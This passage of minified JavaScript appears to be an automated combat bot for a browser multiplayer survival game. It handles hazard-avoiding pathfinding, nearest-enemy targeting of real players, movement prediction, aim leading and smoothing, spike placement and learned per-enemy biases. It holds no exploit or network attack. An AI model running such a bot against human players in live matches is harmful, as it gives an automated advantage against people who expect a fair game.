        if (!$ || $.isDead || $.type !== V.trap) continue;
        if (Math.hypot($.x - J.target.x, $.y - J.target.y) <= Q) return !0
    }
    return !1
}

function botNearestTrapToEnemy(J, Q = 82) {
    if (!J || !J.target) return null;
    let Y = null, $ = Number.POSITIVE_INFINITY;
    for (let H = 0; H < jJ.length; H++) {
        let F = jJ[H];
        if (!F || F.isDead || F.type !== V.trap) continue;
        let G = F.x - J.target.x, q = F.y - J.target.y, K = Math.hypot(G, q);
        if (K <= Q && K < $) $ = K, Y = F
    }
    return Y
}

function botNearestOwnTrapToEnemy(J, Q = 170) {
    if (!J || !J.target || !botOwnTraps || botOwnTraps.length === 0) return null;
    let Y = null, $ = Number.POSITIVE_INFINITY;
    for (let H = 0; H < jJ.length; H++) {
        let F = jJ[H];
        if (!F || F.isDead || F.type !== V.trap) continue;
        if (!botOwnTraps.some((G) => Math.hypot(G.x - F.x, G.y - F.y) <= 90)) continue;
        let G = Math.hypot(F.x - J.target.x, F.y - J.target.y);
        if (G <= Q && G < $) $ = G, Y = F
    }
    if (!Y) return null;
    return {target: Y, dist: $}
}

function botIsOwnHazard(J) {
    if (!J) return !1;
    if (J.type === V.trap) return botOwnTraps.some((Q) => Math.hypot(Q.x - J.x, Q.y - J.y) <= 90);
    if (J.type === V.spike || J.type === V.spike1 || J.type === V.spike2) return botOwnSpikes.some((Q) => Math.hypot(Q.x - J.x, Q.y - J.y) <= 70);
    return !1
}

function botHazardTypeKey(J) {
    if (!J) return "";
    if (J.type === V.trap) return "trap";
    if (J.type === V.spike || J.type === V.spike1 || J.type === V.spike2) return "spike";
    if (J.type === V.tnt) return "tnt";
    if (J.type === V.nuke) return "nuke";
    if (J.type === V.cannon || J.type === V.cannon1 || J.type === V.cannon2) return "cannon";
    return ""
}

function botHazardTypeBias(J) {
    if (!J) return 0;
    return Math.max(-10, Math.min(42, botDangerTypeLearn[J] || 0))
}

function botAdjustHazardTypeLearn(J, Q) {
    if (!J || !Q) return !1;
    let Y = botHazardTypeBias(J), $ = Math.max(-10, Math.min(42, Y + Q));
    if ($ === Y) return !1;
    if ($ === 0) delete botDangerTypeLearn[J]; else botDangerTypeLearn[J] = $;
    return !0
}

function botBoostSpikeRisk(J, Q, Y = 340) {
    if (!A) return 0;
    let $ = Math.hypot(J, Q);
    if (!Number.isFinite($) || $ < 0.08) return 0;
    let H = J / $, F = Q / $, G = Math.max(130, Math.min(560, Y)), q = H * G, K = F * G, B = q * q + K * K;
    if (B < 1) return 0;
    let W = 0;
    for (let M = 0; M < jJ.length; M++) {
        let N = jJ[M];
        if (!N || N.isDead || !N.isStaticObject) continue;
        if (N.type !== V.spike && N.type !== V.spike1 && N.type !== V.spike2) continue;
        if (botIsOwnHazard(N)) continue;
        let O = N.x - A.x, b0 = N.y - A.y, b1 = (O * q + b0 * K) / B;
        if (b1 < -0.06 || b1 > 1.06) continue;
        if (b1 < 0) b1 = 0; else if (b1 > 1) b1 = 1;
        let b2 = q * b1, b3 = K * b1, b4 = Math.hypot(O - b2, b0 - b3),
            b5 = (N.size || 40) + 28 + Math.max(0, botBoostSpikeLearn) * 1.3, b6 = b4 - b5;
        if (b6 < -6) W += 5 + (-b6) / 11; else if (b6 < 54) W += (54 - b6) / 16
    }
    return W
}

function botRiverBounds() {
    if (!b || !b.river || b.river.length < 2) return null;
    let J = Number(b.river[0]), Q = Number(b.river[1]);
    if (!Number.isFinite(J) || !Number.isFinite(Q)) return null;
    if (Q < J) {
        let Y = J;
        J = Q, Q = Y
    }
    return {min: J, max: Q}
}

function botWaterPenaltyAt(J, Q) {
    let Y = botRiverBounds();
    if (!Y) return 0;
    let $ = botWaterFightAvoid ? 1.35 : botWaterTrackingBypass ? .26 : 1, H = 22, F = 86,
        G = J >= Y.min - H && J <= Y.max + H, q = Q >= Y.min - H && Q <= Y.max + H;
    if (G || q) return 240 * $;
    let K = J >= Y.min - F && J <= Y.max + F, B = Q >= Y.min - F && Q <= Y.max + F;
    if (K || B) return 38 * $;
    return 0
}

function botWouldEnterWater(J, Q, Y = 96) {
    if (!A) return !1;
    let $ = Math.hypot(J, Q);
    if (!Number.isFinite($) || $ < 0.08) return !1;
    let H = J / $, F = Q / $, G = A.x + H * Y, q = A.y + F * Y;
    return botWaterPenaltyAt(G, q) >= 220
}

function botPathfindDirection(J, Q, Y = null, $ = null) {
    if (!A) return {x: J, y: Q};
    let H = Math.hypot(J, Q);
    if (!Number.isFinite(H) || H < 0.08) return {x: J, y: Q};
    let F = Y !== null && $ !== null ? Math.hypot(Y, $) || 1 : H, G = Y !== null && $ !== null ? Y / F : J / H,
        q = Y !== null && $ !== null ? $ / F : Q / H, K = Date.now(), B = !!(botStuckSince && K - botStuckSince >= 120),
        W = [], M = botWouldEnterWater(J, Q, 96), N0 = botNearbyCannonThreat(600), O0 = botNearbyEnemySniperThreat(640),
        bA = Math.max(0, botHazardTypeBias("cannon")), bB = Math.max(0, botHazardTypeBias("sniper")),
        bC = Math.max(0, N0.count - 1), bD = Math.max(0, O0.count - 1);
    for (let N = 0; N < jJ.length; N++) {
        let O = jJ[N];
        if (!O || O.isDead || !O.isStaticObject) continue;
        let b0 = O.type, b1 = b0 === V.trap || b0 === V.spike || b0 === V.spike1 || b0 === V.spike2,
            b2 = b0 === V.tnt || b0 === V.nuke, b2a = botIsCannonType(b0), b3 = !!(b1 || b2 || b2a), b4 = b3 ? botHazardTypeKey(O) : "",
            b5 = b4 ? Math.max(0, botHazardTypeBias(b4)) : 0;
        if (b3 && botIsOwnHazard(O)) continue;
        let b6 = (O.size || 40) + (b2a ? 52 : b3 ? 30 : 24) + b5 * 2.2 + (b2a ? bC * 5 + bA * 2.8 : 0),
            b7 = O.x - A.x, b8 = O.y - A.y, b9 = Math.hypot(b7, b8);
        if (b9 > 240 + b6 + b5 * 2) continue;
        W.push({x: O.x, y: O.y, r: b6, hazard: b3, learn: b5, cannon: b2a, sniper: !1})
    }
    if (O0.count > 0) {
        let N = bB + Math.min(9, bD * 1.7);
        for (let O = 0; O < O0.list.length; O++) {
            let b0 = O0.list[O];
            if (!b0) continue;
            let b1 = 92 + b0.weight * 18 + N * 2.4 + bD * 6;
            W.push({x: b0.x, y: b0.y, r: b1, hazard: !0, learn: N, cannon: !1, sniper: !0})
        }
    }
    let bE = N0.count > 0 || O0.count > 0;
    if (W.length === 0 && !B && !M && !bE) return {x: J, y: Q};
    let bF = botNearestPvpTarget(), bG = bF && bF.target && bF.target.item ? botDeathEnemyWeaponClass(bF.target.item.name || "") : "u",
        bH = bF && Number.isFinite(bF.dist) ? bF.dist : 999, bI = bF && bF.target ? bF.target.health || 1 : 1, bJ = A.health || 1,
        bK = !!(A.item && A.item.isFood);
    let N = A.x + J * 84, O = A.y + Q * 84, b0 = M;
    for (let b1 = 0; b1 < W.length; b1++) {
        let b2 = W[b1], b3 = Math.hypot(N - b2.x, O - b2.y) - b2.r, b4 = Math.max(0, b2.learn || 0);
        if (b3 < (b2.hazard ? 58 + b4 * 1.8 : 24)) {
            b0 = !0;
            break
        }
    }
    if (!b0 && !B) return {x: J, y: Q};
    let b1 = Math.atan2(q, G), b2 = B ? [0, .45, -.45, .9, -.9, 1.35, -1.35, 1.8, -1.8, Math.PI] : [0, .32, -.32, .65, -.65, .98, -.98, 1.3, -1.3],
        b3 = J / H, b4 = Q / H, b5 = -1e9;
    for (let b6 = 0; b6 < b2.length; b6++) {
        let b7 = b2[b6], b8 = b1 + b7, b9 = Math.cos(b8), c0 = Math.sin(b8), c1 = b9 * G + c0 * q,
            c2 = c1 * 118 - Math.abs(b7) * 13, c3 = Number.POSITIVE_INFINITY, c4 = 0;
        for (let c5 = 0; c5 < W.length; c5++) {
            let c6 = W[c5], c7 = Number.POSITIVE_INFINITY, c8 = [60, 96, 132];
            for (let c9 = 0; c9 < c8.length; c9++) {
                let d0 = c8[c9], d1 = A.x + b9 * d0, d2 = A.y + c0 * d0, d3 = Math.hypot(d1 - c6.x, d2 - c6.y) - c6.r;
                if (d3 < c7) c7 = d3
            }
            let d0 = Math.max(0, c6.learn || 0);
            if (c7 < c3) c3 = c7;
            if (c7 < -8) c4 += (c6.cannon ? 320 : c6.sniper ? 290 : c6.hazard ? 260 : 180) + d0 * 24;
            else if (c6.cannon && c7 < 82) c4 += (82 - c7) * (4.8 + d0 * 0.14);
            else if (c6.sniper && c7 < 98) c4 += (98 - c7) * (4 + d0 * 0.13);
            else if (c6.hazard && c7 < 56) c4 += (56 - c7) * (3.2 + d0 * 0.12);
            else if (c7 < 18) c4 += (18 - c7) * (1.4 + d0 * 0.05);
            if (d0 > 0 && c7 < 84) c4 += (84 - c7) * d0 * 0.1
        }
        let c5 = 0, c6 = 0, c7 = [84, 132, 196, 280, 360, 520];
        for (let c8 = 0; c8 < c7.length; c8++) {
            let c9 = c7[c8], d0 = A.x + b9 * c9, d1 = A.y + c0 * c9, d2 = botWaterPenaltyAt(d0, d1);
            if (d2 > c5) c5 = d2;
            c6 += d2
        }
        if (c5 >= 220) c4 += 210;
        if (c6 > 0) c4 += c6 * .42;
        let c8 = !!(c5 >= 220), c9 = !!(c4 >= 120), d0 = botDeathStepKey({
            action: "evade",
            dist: bH,
            hp: bJ,
            ehp: bI,
            enemyWeap: bG,
            inTrap: !1,
            enemyTrapped: !1,
            explosive: c9,
            stuck: B,
            water: c8,
            holdingFood: bK
        }), d1 = botDeathRiskForStep(d0);
        if (d1 > 0) c2 -= Math.min(210, d1 * .72);
        c2 += Math.max(-96, Math.min(120, c3)) * .58, c2 -= c4;
        if (c1 < -.28) c2 -= 40;
        if (c2 > b5) b5 = c2, b3 = b9, b4 = c0
    }
    return {x: b3, y: b4}
}

function botNearestDangerHazard(J = 140) {
    if (!A) return null;
    let Q = null, Y = Number.POSITIVE_INFINITY, $0 = botNearbyCannonThreat(Math.max(220, J + 180)),
        H0 = botNearbyEnemySniperThreat(Math.max(240, J + 240));
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead) continue;
        if (H.type !== V.trap && H.type !== V.spike && H.type !== V.spike1 && H.type !== V.spike2 && H.type !== V.tnt && H.type !== V.nuke && !botIsCannonType(H.type)) continue;
        if (botIsOwnHazard(H)) continue;
        let F = H.x - A.x, G = H.y - A.y, q = Math.hypot(F, G), K = botHazardTypeKey(H), B = Math.max(0, botHazardTypeBias(K)),
            W = q - B * 8 - (botIsCannonType(H.type) ? Math.max(0, $0.count - 1) * 5 : 0);
        if (q <= J + B * 9 && W < Y) Y = W, Q = H
    }
    if (H0.count > 0 && H0.list.length > 0) {
        let $ = H0.list[0], H = Math.max(0, botHazardTypeBias("sniper")), F = $.dist - H * 7 - Math.max(0, H0.count - 1) * 10;
        if (F < Y && $.dist <= J + H * 9 + Math.max(0, H0.count - 1) * 40) {
            let G = $.x - A.x, q = $.y - A.y, K = Math.hypot(G, q) || 1;
            return {target: null, dx: G, dy: q, dist: K, nx: G / K, ny: q / K, typeKey: "sniper", learn: H}
        }
    }
    if (!Q) return null;
    let $ = Q.x - A.x, H = Q.y - A.y, F = Math.hypot($, H) || 1, G = botHazardTypeKey(Q);
    return {target: Q, dx: $, dy: H, dist: F, nx: $ / F, ny: H / F, typeKey: G, learn: botHazardTypeBias(G)}
}

function botSpikeCircleAroundSelf(J = 132) {
    if (!A) return {count: 0, sectors: 0, circle: !1};
    let Q = 0, Y = 0;
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead) continue;
        if (H.type !== V.spike && H.type !== V.spike1 && H.type !== V.spike2) continue;
        if (botIsOwnHazard(H)) continue;
        let F = H.x - A.x, G = H.y - A.y, q = Math.hypot(F, G);
        if (q > J || q < 22) continue;
        Q++;
        let K = Math.atan2(G, F) + Math.PI, B = Math.floor(K / (Math.PI / 4));
        if (B < 0) B = 0;
        if (B > 7) B = 7;
        Y |= 1 << B
    }
    let $ = 0;
    for (let H = 0; H < 8; H++) $ += Y >> H & 1;
    return {count: Q, sectors: $, circle: Q >= 5 && $ >= 5}
}

function botNearestExplosiveThreat(J = 280) {
    if (!A) return null;
    let Q = null, Y = Number.POSITIVE_INFINITY;
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead || !H.isStaticObject) continue;
        if (H.type !== V.tnt && H.type !== V.nuke) continue;
        let F = H.x - A.x, G = H.y - A.y, q = Math.hypot(F, G), K = H.type === V.nuke ? J + 120 : J;
        if (q <= K && q < Y) Y = q, Q = H
    }
    if (!Q) return null;
    let $ = Q.x - A.x, H = Q.y - A.y, F = Math.hypot($, H) || 1, G = Q.type === V.nuke ? 360 : 250;
    return {target: Q, dx: $, dy: H, dist: F, nx: $ / F, ny: H / F, avoidDist: G}
}

function botIsCannonType(J) {
    return J === V.cannon || J === V.cannon1 || J === V.cannon2
}

function botCannonWeightByType(J) {
    if (J === V.cannon2) return 1.35;
    if (J === V.cannon1) return 1.15;
    return 1
}

function botNearbyCannonThreat(J = 560) {
    if (!A) return {count: 0, weighted: 0, dist: Number.POSITIVE_INFINITY, score: 0, list: []};
    let Q = 0, Y = 0, $ = Number.POSITIVE_INFINITY, H = [];
    for (let F = 0; F < jJ.length; F++) {
        let G = jJ[F];
        if (!G || G.isDead || !G.isStaticObject || !botIsCannonType(G.type)) continue;
        let q = G.x - A.x, K = G.y - A.y, B = Math.hypot(q, K);
        if (B > J) continue;
        let W = botCannonWeightByType(G.type);
        Q++, Y += W;
        if (B < $) $ = B;
        H.push({x: G.x, y: G.y, dist: B, type: G.type, weight: W})
    }
    H.sort((F, G) => F.dist - G.dist);
    if (H.length > 12) H = H.slice(0, 12);
    let F = Number.isFinite($) ? Math.max(0, (J - $) / 170) : 0, G = Y + F;
    return {count: Q, weighted: Y, dist: $, score: G, list: H}
}

function botNearbyEnemySniperThreat(J = 620) {
    if (!A) return {count: 0, weighted: 0, dist: Number.POSITIVE_INFINITY, score: 0, list: []};
    let Q = 0, Y = 0, $ = Number.POSITIVE_INFINITY, H = [];
    for (let F = 0; F < eJ.length; F++) {
        let G = eJ[F];
        if (!G || G === A || G.isDead || !G.isActualPlayer || botIsSameClanPlayer(G)) continue;
        let q = G.item ? G.item.name || "" : "";
        if (!(q.includes("Musket") || q.includes("Sniper") || q.includes("Gunner"))) continue;
        let K = G.x - A.x, B = G.y - A.y, W = Math.hypot(K, B);
        if (W > J) continue;
        let M = q.includes("Sniper") ? 1.3 : q.includes("Gunner") ? 1.2 : 1.1;
        Q++, Y += M;
        if (W < $) $ = W;
        H.push({x: G.x, y: G.y, dist: W, weight: M, id: G.id})
    }
    H.sort((F, G) => F.dist - G.dist);
    if (H.length > 10) H = H.slice(0, 10);
    let F = Number.isFinite($) ? Math.max(0, (J - $) / 190) : 0, G = Y + F;
    return {count: Q, weighted: Y, dist: $, score: G, list: H}
}

function botNearestBreakableObstacle(J = 96) {
    if (!A) return null;
    let Q = null, Y = Number.POSITIVE_INFINITY;
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead || !H.isStaticObject) continue;
        let F = H.type;
        if (F !== V.wall && F !== V.wall1 && F !== V.wall2 && F !== V.blocker && F !== V.cannon && F !== V.cannon1 && F !== V.cannon2 && F !== V.display && F !== V.trap && F !== V.spike && F !== V.spike1 && F !== V.spike2 && F !== V.tnt && F !== V.nuke) continue;
        let G = Math.hypot(H.x - A.x, H.y - A.y), q = (H.size || 40) + 20;
        if (G > J && G > q) continue;
        if (G < Y) Y = G, Q = H
    }
    if (!Q) return null;
    let $ = Q.x - A.x, H = Q.y - A.y, F = Math.hypot($, H) || 1;
    return {target: Q, dx: $, dy: H, dist: F, nx: $ / F, ny: H / F}
}

function botPathClearToTarget(J, Q = 520) {
    if (!A || !J || !J.target) return !1;
    let Y = J.target.x - A.x, $ = J.target.y - A.y, H = Math.hypot(Y, $) || 1, F = Math.min(Q, H);
    if (F < 120) return !1;
    let G = Y / H, q = $ / H, K = A.x + G * F, B = A.y + q * F, W = K - A.x, M = B - A.y, N = W * W + M * M;
    if (N < 1) return !1;
    for (let O = 0; O < jJ.length; O++) {
        let b0 = jJ[O];
        if (!b0 || b0.isDead || !b0.isStaticObject) continue;
        let b1 = b0.type;
        if (b1 !== V.wall && b1 !== V.wall1 && b1 !== V.wall2 && b1 !== V.blocker && b1 !== V.cannon && b1 !== V.cannon1 && b1 !== V.cannon2 && b1 !== V.display && b1 !== V.trap && b1 !== V.spike && b1 !== V.spike1 && b1 !== V.spike2 && b1 !== V.tnt && b1 !== V.nuke) continue;
        let b2 = b0.x - A.x, b3 = b0.y - A.y, b4 = (b2 * W + b3 * M) / N;
        if (b4 <= 0 || b4 >= 1) continue;
        let b5 = A.x + b4 * W, b6 = A.y + b4 * M, b7 = Math.hypot(b0.x - b5, b0.y - b6), b8 = (b0.size || 40) + 24;
        if (b7 < b8) return !1
    }
    return !0
}

function botBoostOpenSpaceOk(J, Q = 170) {
    if (!A || !J || !J.target) return !1;
    let Y = J.target.x - A.x, $ = J.target.y - A.y, H = Math.hypot(Y, $) || 1;
    if (H < Q) return !1;
    let F = Y / H, G = $ / H, q = Math.min(H, Math.max(Q, 340)), K = A.x + F * q, B = A.y + G * q, W = K - A.x,
        M = B - A.y, N = W * W + M * M;
    if (N < 1) return !1;
    let O = 0, b0 = Number.POSITIVE_INFINITY;
    for (let b1 = 0; b1 < jJ.length; b1++) {
        let b2 = jJ[b1];
        if (!b2 || b2.isDead || !b2.isStaticObject) continue;
        let b3 = b2.type;
        if (b3 !== V.wall && b3 !== V.wall1 && b3 !== V.wall2 && b3 !== V.blocker && b3 !== V.cannon && b3 !== V.cannon1 && b3 !== V.cannon2 && b3 !== V.display && b3 !== V.trap && b3 !== V.spike && b3 !== V.spike1 && b3 !== V.spike2 && b3 !== V.tnt && b3 !== V.nuke) continue;
        let b4 = (b2.size || 40) + 30, b5 = b2.x - A.x, b6 = b2.y - A.y, b7 = (b5 * W + b6 * M) / N,
            b8 = b7 <= 0 ? A.x : b7 >= 1 ? K : A.x + b7 * W, b9 = b7 <= 0 ? A.y : b7 >= 1 ? B : A.y + b7 * M,
            c0 = Math.hypot(b2.x - b8, b2.y - b9) - b4, c1 = Math.hypot(b2.x - A.x, b2.y - A.y) - (b4 + 16),
            c2 = Math.hypot(b2.x - J.target.x, b2.y - J.target.y) - (b4 + 20);
        if (c0 < b0) b0 = c0;
        if (c0 < 0 || c1 < 0 || c2 < 0) {
            O++;
            if (O >= 3) return !1
        }
    }
    return O <= 2 && (Number.isFinite(b0) ? b0 > 8 : !0) && botPathClearToTarget(J, Math.min(700, Math.max(320, H - 20)))
}

function botEnemyForwardDir(J) {
    if (!J || !J.target) return {x: Number.isFinite(J && J.nx) ? J.nx : 1, y: Number.isFinite(J && J.ny) ? J.ny : 0};
    let Q = 0, Y = 0;
    if (Number.isFinite(J.target.angle)) Q = Math.cos(J.target.angle), Y = Math.sin(J.target.angle);
    let $ = Math.hypot(Q, Y);
    if ($ < 0.1 && J.target.id === botTrackedEnemyId) {
        let H = Math.hypot(botTrackedEnemyVx, botTrackedEnemyVy);
        if (H > 0.015) Q = botTrackedEnemyVx / H, Y = botTrackedEnemyVy / H, $ = 1
    }
    if ($ < 0.1) {
        let H = J.target.x - A.x, F = J.target.y - A.y, G = Math.hypot(H, F) || 1;
        Q = H / G, Y = F / G
    }
    return {x: Q, y: Y}
}

function botBoostFrontDirection(J, Q, Y) {
    if (!A || !J || !J.target) return botNormalizeVec(Q, Y, Q, Y);
    let $ = botEnemyForwardDir(J), H = Math.max(44, Math.min(120, J.dist * 0.42)),
        F = J.target.x + $.x * H, G = J.target.y + $.y * H;
    return botNormalizeVec(F - A.x, G - A.y, Q, Y)
}

function botBoostInFrontOfTarget(J, Q = 22) {
    if (!A || !J || !J.target) return !1;
    let Y = botEnemyForwardDir(J), $ = A.x - J.target.x, H = A.y - J.target.y;
    return $ * Y.x + H * Y.y > Q
}

function botOwnSpikeCountNearSelf(J = 130) {
    if (!A || !botOwnSpikes || botOwnSpikes.length === 0) return 0;
    let Q = 0;
    for (let Y = 0; Y < botOwnSpikes.length; Y++) {
        let $ = botOwnSpikes[Y];
        if (!$) continue;
        if (Math.hypot($.x - A.x, $.y - A.y) <= J) Q++
    }
    return Q
}

function botOwnTrapCountNearSelf(J = 145) {
    if (!A || !botOwnTraps || botOwnTraps.length === 0) return 0;
    let Q = 0;
    for (let Y = 0; Y < botOwnTraps.length; Y++) {
        let $ = botOwnTraps[Y];
        if (!$) continue;
        if (Math.hypot($.x - A.x, $.y - A.y) <= J) Q++
    }
    return Q
}

function botMarkOwnSpike(Q) {
    if (!A) return;
    botOwnSpikes.push({x: A.x, y: A.y, until: Q + 45000});
    if (botOwnSpikes.length > 96) botOwnSpikes.shift()
}

function botCanPlaceSpikeNow(Q, J = !1) {
    if (!A) return !1;
    let Y = botOwnSpikeCountNearSelf(J ? 150 : 130), $ = Math.max(110, 260 - Math.max(0, botSpikeLearn) * 10 - Math.max(0, botCombatLearn) * 6);
    if (Y >= 4) $ = Math.max($, 360);
    if (Y >= 7) return !1;
    let H = botNearestTrapNearSelf(125), F = !!(H && botOwnTraps.some((G) => Math.hypot(H.x - G.x, H.y - G.y) <= 90));
    if (F && H && Math.hypot(H.x - A.x, H.y - A.y) < 104) return !1;
    return Q - botLastSpikeAt >= $
}

function botNearestMinimapPlayer() {
    if (!A || !a) return null;
    let J = null, Q = Number.POSITIVE_INFINITY, Y = null, $ = Number.POSITIVE_INFINITY, H = Date.now();
    for (let F in a) {
        let G = a[F];
        if (!G || !G.player) continue;
        let q = G.player;
        if (!q || q === A || q.isDead) continue;
        if (botBodyguardIsProtectedId(q.id)) continue;
        let K = q.x - A.x, B = q.y - A.y, W = K * K + B * B;
        if (W < $) $ = W, Y = q;
        if (botIsRecentTarget(q.id, H)) continue;
        if (W < Q) Q = W, J = q
    }
    if (!J) J = Y;
    if (!J) return null;
    let F = J.x - A.x, G = J.y - A.y, q = Math.hypot(F, G) || 1;
    return {target: J, dx: F, dy: G, dist: q, nx: F / q, ny: G / q}
}

function botNearestPvpTarget() {
    let J = null;
    let Q = botNearestEnemy(!1);
    if (Q) J = Q;
    let Y = botNearestMinimapPlayer();
    if (Y && (!J || Y.dist < J.dist)) J = Y;
    return J
}

function botEnemyById(J, Q = !1) {
    if (!A || J === null || J === void 0 || J < 0) return null;
    if (botBodyguardIsProtectedId(J)) return null;
    for (let Y = 0; Y < eJ.length; Y++) {
        let $ = eJ[Y];
        if (!$ || $ === A || $.isDead || !$.isActualPlayer || $.id !== J) continue;
        if (Q && !botEnemyOnScreen($)) continue;
        let H = $.x - A.x, F = $.y - A.y, G = Math.hypot(H, F) || 1;
        return {target: $, dx: H, dy: F, dist: G, nx: H / G, ny: F / G}
    }
    if (!a) return null;
    for (let Y in a) {
        let $ = a[Y];
        if (!$ || !$.player) continue;
        let H = $.player;
        if (!H || H === A || H.isDead || H.id !== J) continue;
        let F = H.x - A.x, G = H.y - A.y, q = Math.hypot(F, G) || 1;
        return {target: H, dx: F, dy: G, dist: q, nx: F / q, ny: G / q}
    }
    return null
}

function botNormalizeVec(J, Q, Y = 1, $ = 0) {
    let H = Math.hypot(J, Q);
    if (!Number.isFinite(H) || H < 1e-4) {
        let F = Math.hypot(Y, $) || 1;
        return {x: Y / F, y: $ / F}
    }
    return {x: J / H, y: Q / H}
}

function botUpdateTrackedEnemyState(J, Q) {
    if (!J || J.id === null || J.id === void 0) return;
    if (botTrackedEnemyId !== J.id || botTrackedEnemyAt <= 0) {
        botTrackedEnemyId = J.id, botTrackedEnemyX = J.x, botTrackedEnemyY = J.y, botTrackedEnemyAt = Q, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0;
        return
    }
    let Y = Q - botTrackedEnemyAt;
    if (Y >= 12 && Y <= 420) {
        let $ = (J.x - botTrackedEnemyX) / Y, H = (J.y - botTrackedEnemyY) / Y, F = Math.hypot($, H),
            G = J.isSnow ? .48 : .76;
        if (F > G) {
            let q = G / (F || 1);
            $ *= q, H *= q
        }
        let q = Y < 70 ? .58 : Y < 130 ? .46 : .34;
        botTrackedEnemyVx = botTrackedEnemyVx * (1 - q) + $ * q, botTrackedEnemyVy = botTrackedEnemyVy * (1 - q) + H * q
    } else if (Y > 800) botTrackedEnemyVx *= .5, botTrackedEnemyVy *= .5;
    botTrackedEnemyX = J.x, botTrackedEnemyY = J.y, botTrackedEnemyAt = Q
}

function botPredictTrackedPosition(J = 0) {
    let Q = Math.max(0, Math.min(420, J));
    return {x: botTrackedEnemyX + botTrackedEnemyVx * Q, y: botTrackedEnemyY + botTrackedEnemyVy * Q}
}

function botLeadDirection(J, Q, Y = !1) {
    if (!A || !J) return botNormalizeVec(botAimSmoothX, botAimSmoothY, 1, 0);
    let $ = J.dx, H = J.dy, F = Number.isFinite(J.nx) ? J.nx : 0, G = Number.isFinite(J.ny) ? J.ny : 0,
        q = Number.isFinite(J.dist) && J.dist > 0 ? J.dist : Math.hypot($, H) || 1,
        K = Math.max(36, Math.min(320, 56 + q * (Y ? .34 : .21)));
    if (A.isSnow) K *= .84;
    if (J.target && J.target.isSnow) K *= .82;
    if (J.target && J.target.id === botTrackedEnemyId) {
        let B = J.target.x + botTrackedEnemyVx * K, W = J.target.y + botTrackedEnemyVy * K;
        $ = B - A.x, H = W - A.y
    } else if (!J.target && botTrackedEnemyId !== -1 && botTrackedLostUntil > Q) {
        let B = botPredictTrackedPosition(K), W = B.x - A.x, M = B.y - A.y;
        if (Math.hypot(W, M) > 1) $ = W, H = M
    }
    let B = botNormalizeVec($, H, F || 1, G), W = Math.max(.2, Math.min(.78, .28 + q / (Y ? 520 : 760))),
        M = F * (1 - W) + B.x * W, N = G * (1 - W) + B.y * W;
    return botNormalizeVec(M, N, B.x, B.y)
}

function botApplyAimSmoothing(J, Q, Y = .58) {
    let $ = botNormalizeVec(J, Q, 1, 0);
    if (!Number.isFinite(botAimSmoothX) || !Number.isFinite(botAimSmoothY) || Math.abs(botAimSmoothX) + Math.abs(botAimSmoothY) < .01) {
        botAimSmoothX = $.x, botAimSmoothY = $.y;
        return $
    }
    let H = Math.max(.12, Math.min(.92, Y));
    botAimSmoothX = botAimSmoothX * (1 - H) + $.x * H, botAimSmoothY = botAimSmoothY * (1 - H) + $.y * H;
    let F = botNormalizeVec(botAimSmoothX, botAimSmoothY, $.x, $.y);
    return botAimSmoothX = F.x, botAimSmoothY = F.y, F
}

function botMusketAimDirection(J, Q, Y = 1, $ = 0) {
    let H = botNormalizeVec(Y, $, 1, 0), F = botLeadDirection(J, Q, !0),
        G = Math.max(0, Math.min(12, botMusketFailStreak || 0)), q = Math.max(0, -botMusketAimLearn || 0),
        K = Math.max(.34, Math.min(.94, .48 + G * .035 + q * .012)),
        B = H.x * (1 - K) + F.x * K, W = H.y * (1 - K) + F.y * K;
    return botNormalizeVec(B, W, F.x, F.y)
}

function botUtilityContextKey(J, Q, Y, $, H) {
    if (!J || !J.target) return "none";
    let F = J.dist < 150 ? "d0" : J.dist < 250 ? "d1" : "d2", G = J.target.health || 1,
        q = G < .35 ? "e0" : G < .7 ? "e1" : "e2", K = Q ? "t1" : "t0",
        B = Y ? "wr" : $ ? "wm" : J.target.item && J.target.item.isFood ? "wf" : "wo", W = H ? "h1" : "h0";
    return F + "|" + q + "|" + B + "|" + W + "|" + K
}

function botUtilityLearnBias(J) {
    if (!J || J === "none") return 0;
    return Math.max(-30, Math.min(30, botUtilityLearn[J] || 0))
}

function botUtilitySeenCount(J) {
    if (!J || J === "none") return 0;
    return Math.max(0, Math.min(1800, Number(botUtilitySeen[J] || 0)))
}

function botAdjustUtilityLearn(J, Q, Y = 1) {
    if (!J || J === "none" || !Q) return !1;
    let $ = botUtilityLearnBias(J), H = botUtilitySeenCount(J), F = Number(Y);
    if (!Number.isFinite(F) || F <= 0) F = 1;
    let G = Math.max(0, 1.4 - H * .0013), q = Q > 0 ? 1 : -1, b0 = q < 0 ? BOT_LEARN_FAIL_BONUS : 1, b2 = botLearnAdaptiveScale(Q, H),
        K = Math.abs(Q) * .46 * F * (1 + G * .98 + Math.max(0, -botFightOutcomeEma) * .52 + Math.max(0, botDangerLearn - 4) * .055) * BOT_LEARN_INTENSITY * b0,
        B = q * K * b2, W = Math.max(-30, Math.min(30, $ + B));
    if (Math.abs(W) < .04) {
        if (!$ && !botUtilitySeen[J]) return !1;
        delete botUtilityLearn[J], delete botUtilitySeen[J];
        return !0
    }
    if (Math.abs(W - $) < .005) return !1;
    botUtilityLearn[J] = W, botUtilitySeen[J] = Math.max(0, Math.min(1800, H + 1));
    if (J.indexOf("|a:") !== -1) {
        let b3 = J.split("|a:")[0];
        if (b3 && b3 !== "none" && b3 !== J) {
            let b4 = botUtilityLearnBias(b3), b5 = botUtilitySeenCount(b3),
                b6 = Math.max(-30, Math.min(30, b4 + B * .3)),
                b7 = Math.max(0, Math.min(1800, b5 + Math.max(1, Math.floor((H + 1) * .08))));
            botUtilityLearn[b3] = b6, botUtilitySeen[b3] = b7
        }
    }
    return !0
}

function botEnemySkillBias(J) {
    if (J === null || J === void 0 || J < 0) return 0;
    return Math.max(-42, Math.min(42, Number(botEnemySkill[String(J)] || 0)))
}

function botAdjustEnemySkill(J, Q) {
    if (J === null || J === void 0 || J < 0 || !Q) return !1;
    let Y = String(J), $ = botEnemySkillBias(J), H = Math.max(-42, Math.min(42, $ + Q * (2.1 + Math.max(0, -botFightOutcomeEma) * .42)));
    if (Math.abs(H) < .05) {
        if (!$ && !botEnemySkill[Y]) return !1;
        delete botEnemySkill[Y];
        return !0
    }
    if (Math.abs(H - $) < .003) return !1;
    botEnemySkill[Y] = H;
    return !0
}

function botEnemyStyleLearnBias(J) {
